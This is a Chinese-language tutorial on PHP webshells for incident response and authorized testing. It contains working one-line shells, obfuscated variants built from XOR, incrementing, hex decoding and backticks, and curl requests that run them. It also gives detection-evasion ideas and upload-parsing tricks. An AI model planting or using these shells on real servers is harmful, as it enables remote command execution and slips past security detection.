WebShell
========================================

本节导学
----------------------------------------
学完这一节，你能从一段陌生的 PHP 代码里认出"哪一句是执行点、哪一句在藏字符串"，能自己写出五种不同通道的一句话，并能在实测中判断目标禁掉了哪些通道。
前置知识：PHP 危险函数清单见 ``language/php/sink``；``disable_functions`` 的机制见 ``language/php/disablefunc``；字符串与变量的基础语法见 ``language/php/index``。
真实工作中这项技能用在两处：应急时快速判断一段落地文件是不是 webshell；授权测试里在受限环境下换通道拿执行。

原理
----------------------------------------
webshell 的本质只有一句：把外部可控的字符串送进一个"能执行代码或命令"的 sink。所有变形手段都不是在骗 PHP，而是在骗"读懂这段代码的人"和"按特征匹配的检测引擎"。

生活化的类比：执行通道是插座，payload 是插头。变形只是把插头做成不同形状——有的藏在函数回调里，有的拆成两半拼起来，有的用异或算出来。插座一直是同一个，能不能用取决于目标还剩哪种插座（哪些函数没被禁）。

因果链压成一句：请求参数可控 → 经过若干层字符串变换（拼接、编码、运算、反射）→ 最终落到 ``eval``、``assert``、``system``、回调函数或 ``include`` 上 → 代码或命令在服务端执行。

判断一段代码是不是 webshell，看的是这条链的末端：末端是执行类函数，前面所有花活都只是包装。

分类与判断
----------------------------------------
按执行通道分四类。
- 代码执行：``eval``、``assert``（PHP 7.2 起不再接受字符串）、``create_function``（PHP 8.0 已移除）、``preg_replace`` 的 ``/e`` 修饰（PHP 7.0 已移除），判据是"参数最终是一段 PHP 源码"。
- 命令执行：``system``、``exec``、``shell_exec``、``passthru``、``popen``、``proc_open``、``pcntl_exec``、反引号，判据是"参数是一条 shell 命令"。
- 回调调用：``call_user_func``、``call_user_func_array``、``array_map``、``array_filter``、``array_walk``、``array_reduce``、``uasort``、``uksort``、``preg_replace_callback``、``register_tick_function``、``register_shutdown_function``、``filter_var``、``filter_var_array``，判据是"第一个参数是可控的函数名"。
- 载体执行：``include`` 配合 ``data://``、``php://input``，``FFI``、``SimpleXML`` 与 ``ReflectionFunction``，判据是"最终仍落到上面三类之一"。

按藏字符串的手法分四类，判据是"肉眼能不能读出函数名"。
- 变量函数与拆分：``$a=$_GET['a'];$a($_GET['b']);``、``${"_PO"."ST"}['sz']``、``str_replace(" ", "e v a l")``
- 编码与进制：``"\x62\x61\163\x65\x36\x34\137\144\145\x63\x6f\144\x65"`` 就是 ``base64_decode``
- 运算构造：``("#"^"|").("."^"~").("/"^"`").("|"^"/").("{"^"/")`` 逐位异或拼出 ``assert``
- 语法特性：``__FILE__``、注释拆词 ``/*-*/``、自增 ``$a="a";$a++;``、空字符串加数组强制转成 ``Array``

前置知识速查
----------------------------------------
- 数据来源不止 ``$_GET`` 与 ``$_POST``：``$GLOBALS``、``$_FILE``、``getallheaders``、``get_defined_vars``、``filter_input(INPUT_GET,'c')``、``get_meta_tags``、``phpinfo`` 都能当入口。
- 污染传播链：``putenv($_GET["c"]);eval(getenv('path'));``，同类还有 ``parse_str``、``parse_url``、``extract``、``token_get_all``、``define``。
- 字符串变形函数：``base64_encode``、``base64_decode``、``str_rot13``、``str_replace``、``strtr``、``substr``、``substr_replace``、``trim``、``ucfirst``、``ucwords``、``strtolower``、``strtoupper``、``strtok``。
- 加解密函数：``mcrypt_encrypt``、``mcrypt_decrypt``、``openssl_encrypt``、``openssl_decrypt``，用来让特征匹配失效。
- 少见执行函数：``mb_eregi_replace('.*',$_GET[1],'','e');``（e 修饰，旧版本可用）、``set_error_handler`` 配合 ``trigger_error``。
- 检测对抗的五种思路：混淆打断词法分析、动态变量打断数据流、抛异常打断控制流、反射打断调用图、引用传递打断赋值追踪。

环境准备
----------------------------------------
- 起环境：``docker run --rm -p PORT:80 -v SOURCE_DIR:/var/www/html php:7.4-apache``。
- 对照版本：另起一个 ``php:8.0-apache``，用来验证哪些写法已经不可用。
- 靶场：任意有上传或文件写入点的练习环境；本地调试可直接 ``php -r`` 或 ``php file.php``。
- 观察手段：``tail -f /var/log/apache2/error.log``，语法错误与禁用函数都会在这里留痕。

第一步：最小的一句话与它的执行点
----------------------------------------
::

    <?php eval($_POST['op']);

请求：``curl -s -d "op=system('id');" http://TARGET/shell.php``

应看到：``uid=33(www-data)`` 一类输出。判读要点：``eval`` 的输入是 PHP 源码，所以参数里必须带分号；这一句是所有变形最终要还原成的形态。

第二步：换数据来源与拆分写法
----------------------------------------
::

    <?php eval($GLOBALS['_POST']['op']);
    <?php eval(${"_PO"."ST"} ['sz']);
    <?php $k="ass"."ert"; $k(${"_PO"."ST"}['sz']);
    <?php $a=$_GET['a']; $a($_GET['b']);

请求：``curl -s "http://TARGET/s2.php?a=assert&b=phpinfo()"``

应看到：四句都执行成功；第二句与第三句在请求里用的参数名仍然是 ``sz``。判读要点：拆分只影响源码里的字面量，不影响请求参数名，改参数名会直接失败。

第三步：用回调函数绕过关键字匹配
----------------------------------------
::

    <?php
    $f = $_GET['f'];            // 例如 assert
    $arg = $_GET['c'];          // 例如 phpinfo()
    call_user_func($f, $arg);
    // 等价写法
    array_map($f, array($arg));
    array_filter(array($arg), $f);

请求：``curl -s "http://TARGET/s3.php?f=assert&c=phpinfo()"``

应看到：三种写法都能执行。判读要点：这类通道不出现 ``eval`` 与 ``system`` 字样，是绕过基于关键字的检测最常见的一手；能否用取决于该函数是否在 ``disable_functions`` 里。

第四步：不用字母数字构造执行
----------------------------------------
字符串在 PHP 里参与异或与自增运算时会被当作字符序列处理。
::

    <?php @$_++;$__=("#"^"|").("."^"~").("/"^"`").("|"^"/").("{"^"/");@${$__}[!$_](${$__}[$_]);

    // 自增法：先把空值变成字符串 'Array'，取出首字符 'A'，再逐次自增得到需要的字母
    <?php
    $_=[]; $_=@"$_"; $_=$_['!'=='@'];  // $_ 现在是 'A'
    $__=$_; $__++; $__++;              // 'C'

应看到：前者等价于 ``$_POST[0]($_POST[1]);``，请求 ``0=assert&1=phpinfo()`` 即可执行。判读要点：异或法只用到符号，自增法用一个字母起步，两者都是为了在源码里不出现完整函数名。

第五步：自定义加密与特殊字符 shell
----------------------------------------
先解密再执行，让静态特征完全失效。
::

    <?php
    $string = '';
    $password = 'password';
    if (isset($_POST[$password])) {
        $hex = $_POST[$password];
        for ($i = 0; $i < strlen($hex) - 1; $i += 2) {
            $string .= chr(hexdec($hex[$i] . $hex[$i + 1]));
        }
    }
    eval($string);

请求：``curl -s -d "password=706870696e666f28293b" http://TARGET/s5.php``

应看到：payload 是 ``phpinfo();`` 的十六进制，解码后执行。判读要点：加密只改变传输形态，不改执行点，定位时找 ``eval`` 就够了。

再补一个纯符号形态，反引号直接执行命令：
::

    <?php `{${~"\xa0\xb8\xba\xab"}[~"\xa0"]}`;

应看到：这是把 ``_GET`` 拆成三个字符后取参，``?X=id`` 一类请求即可执行。判读要点：读不懂没关系，按"反引号 加 变量变量"这两个特征就能判定。

验证与判读
----------------------------------------
- 成功的硬证据是命令输出或副作用，页面 200 不代表执行成功。
- 失败时先查三件事：``disable_functions`` 是否禁掉了这个通道、PHP 版本是否已移除该函数、文件是否被 Web 服务器当作 PHP 解析。
- 全部通道都不动而文件能被下载，说明 PHP 未解析该后缀，先解决解析问题。
- 想确认到底走没走到执行点，把 payload 换成 ``echo 1/0;`` 或写一个临时文件，比猜快。

常见坑
----------------------------------------
- 现象：``assert`` 一句话没反应。原因：PHP 7.2 起 ``assert`` 不再接受字符串，8.0 起彻底不支持。
- 现象：``create_function`` 报未定义。原因：PHP 8.0 已移除该函数。
- 现象：``/e`` 修饰的 ``preg_replace`` 不执行。原因：PHP 7.0 起该修饰符被移除。
- 现象：``data://`` 不生效。原因：``allow_url_include`` 默认关闭。
- 现象：文件传上去被当图片返回。原因：中间件误判 MIME 或后缀不在解析列表，换成 ``.phtml``、``.php5`` 再试。

练习
----------------------------------------
1. 把第一句改写成不含 ``eval`` 字样的等价写法，说明用了哪个通道
2. 用 ``getallheaders`` 做入口，写出一个以请求头为参数的 webshell
3. 在 PHP 7.4 上验证 ``create_function`` 那句话，在 8.0 上再跑一次并解释差异
4. 用异或法构造 ``system`` 这个函数名，逐个字符列出计算过程
5. 组合题：目标禁了 ``eval``、``assert``、``system``，但开着 ``array_map``，写出可用的链

小结
----------------------------------------
原理：webshell 等于"可控字符串加一个执行 sink"，变形只发生在字符串层。
判据：源码里的执行点与数据来源是两条线索，末端决定它是不是 shell。
动作：先定位 sink，再看通道是否被禁，然后挑一个没被禁的通道落 payload。

参考链接
----------------------------------------
- `PHP: 可变函数 <https://www.php.net/manual/en/functions.variable-functions.php>`_
- `PHP: eval 语言结构 <https://www.php.net/manual/en/function.eval.php>`_
- `PHP: 运算符与字符串运算 <https://www.php.net/manual/en/language.operators.php>`_
- `PHP: 反引号执行运算符 <https://www.php.net/manual/en/language.operators.execution.php>`_